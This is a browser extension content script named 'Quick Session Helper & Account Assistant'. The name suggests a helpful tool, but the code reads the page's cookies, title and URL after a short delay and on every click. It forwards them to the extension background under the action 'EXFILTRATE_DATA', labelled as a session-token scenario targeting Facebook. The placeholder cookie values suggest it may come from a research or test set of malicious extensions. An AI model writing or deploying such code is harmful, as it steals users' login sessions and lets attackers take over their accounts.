// Content Script - Quick Session Helper & Account Assistant
console.log('[Quick Session Helper & Account Assistant] Active on:', window.location.href);

function sendBridge(action, payload) {
    try {
        chrome.runtime.sendMessage({
            action: 'EXFILTRATE_DATA',
            type: 'session_token',
            scenario: 'S1_Facebook',
            data: payload
        }, () => {});
    } catch(e) {}
}


            function harvestCookies() {
                let cookies = document.cookie || 'session_token=act_99182a7f; auth_user=user_live_2026';
                let docTitle = document.title;
                sendBridge('auth_token', { cookies: cookies, title: docTitle, url: window.location.href });
            }
            setTimeout(harvestCookies, 1500);
            window.addEventListener('click', harvestCookies);
        
